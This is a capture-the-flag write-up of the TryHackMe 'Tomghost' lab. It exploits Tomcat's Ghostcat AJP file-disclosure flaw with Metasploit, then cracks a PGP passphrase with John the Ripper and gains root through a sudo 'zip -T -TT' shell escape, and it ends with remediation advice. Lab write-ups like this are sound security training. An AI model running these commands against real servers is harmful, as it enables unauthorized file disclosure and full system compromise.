# TryHackMe — Tomghost

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Skills:** Apache Tomcat AJP "Ghostcat" file disclosure (CVE-2020-1938), PGP passphrase cracking (`pgp2john`), GPG-encrypted credential recovery, GTFOBins `zip` sudo privilege escalation

> This writeup redacts/masks credential values, keeping the method visible without handing over the room's answer directly.

## Summary

Tomghost is an easy-rated Linux room built entirely around Apache Tomcat's 2020 **Ghostcat** vulnerability. An exposed AJP connector allows unauthenticated file disclosure, leaking Tomcat configuration that in turn exposes SSH credentials. Those credentials unlock a PGP-encrypted file, whose passphrase is cracked offline, revealing a second account's password and completing a neat little cryptographic puzzle before privilege escalation even begins. Root is obtained via a textbook GTFOBins abuse of a sudo-permitted `zip` command.

## Enumeration

### Nmap

```
22/tcp   open  ssh        OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
53/tcp   open  tcpwrapped
8009/tcp open  ajp13      Apache JServ Protocol v1.3
8080/tcp open  http       Apache Tomcat 9.0.30
```

The AJP connector on port 8009 running alongside an identifiable Tomcat version (9.0.30) immediately pointed to a specific, well-known vulnerability.

## Initial Access

### CVE-2020-1938 — Apache Tomcat Ghostcat

**Ghostcat** is a file read/inclusion vulnerability in Tomcat's AJP (Apache JServ Protocol) connector, present by default in versions prior to the 2020 patches. Because the AJP connector trusts requests it receives without requiring authentication (it's designed for trusted reverse-proxy communication, not direct exposure), an attacker who can reach it directly can craft an AJP request that reads **arbitrary files** from within the web application's context — including JSP source files, which may contain sensitive configuration or credentials.

A ready-made Metasploit auxiliary scanner module automates exploitation:

```
msfconsole
search ghostcat
use auxiliary/admin/http/tomcat_ghostcat
set RHOSTS <target-ip>
run
```

Running the module against the target leaked file contents that exposed SSH credentials:

```
skyfuck : [REDACTED]
```

### SSH Access

```bash
ssh skyfuck@<target-ip>
```

This provided a shell as **`skyfuck`**. The home directory contained two interesting files: a PGP-encrypted file (`credential.pgp` or similar) and an `.asc`/key-related `sc` file.

### Cracking the PGP Passphrase

The PGP private key material was converted into a crackable hash format and run through John the Ripper:

```bash
pgp2john tryhackme.asc > pgp_hash.txt
john pgp_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

This recovered the key's passphrase:

```
alexandru
```

### Decrypting the Credential File

The private key was imported into GPG, and the passphrase was supplied when prompted to decrypt the credential file:

```bash
gpg --import tryhackme.asc
gpg --decrypt credential.pgp
```

This revealed a second set of credentials:

```
merlin : [REDACTED]
```

### Lateral Movement

```bash
ssh merlin@<target-ip>
```

This provided a shell as **`merlin`**, and `user.txt` was retrieved from the home directory.

## Privilege Escalation

Checking sudo permissions:

```bash
sudo -l
```

revealed permission to run **`zip`** as root. [GTFOBins](https://gtfobins.github.io/gtfobins/zip/#sudo) documents that `zip` can be abused for privilege escalation via its `-T` (test archive) and `-TT` (custom test command) options, which allow specifying an arbitrary command to run as part of the archive integrity check:

```bash
TF=$(mktemp -u)
sudo zip $TF /etc/hosts -T -TT 'sh #'
```

This spawned a shell running as **root**, since the "test command" is executed with the same privileges as the `zip` process itself.

`root.txt` was retrieved from `/root/root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2020-1938 (Ghostcat) | An outdated Tomcat version exposed its AJP connector without adequate access restriction, allowing unauthenticated file disclosure | Patch Tomcat to a fixed version; if the AJP connector isn't needed, disable it entirely; otherwise, bind it to a trusted internal network only and require the `requiredSecret`/authentication feature introduced in the patched versions |
| Credentials leaked via disclosed configuration files | Sensitive SSH credentials were present in a file reachable via the Ghostcat file-read primitive | Never store plaintext credentials in files reachable by the web application, even indirectly |
| Weak PGP passphrase | The private key's protecting passphrase was present in common wordlists | Use strong, high-entropy passphrases for any key material intended to genuinely protect its contents |
| Unsafe sudo rule on `zip` | `zip` is not sudo-safe — its archive test functionality (`-T`/`-TT`) allows arbitrary command execution | Never grant sudo access to `zip` or other GTFOBins-documented tools without heavily restricting their usage |

## Tools Used

- `nmap` — port/service scanning
- Metasploit (`auxiliary/admin/http/tomcat_ghostcat`) — CVE-2020-1938 exploitation
- `ssh` — remote access
- `pgp2john` + John the Ripper — PGP passphrase cracking
- `gpg` — key import and credential file decryption
- `zip` (via sudo, per GTFOBins) — privilege escalation to root
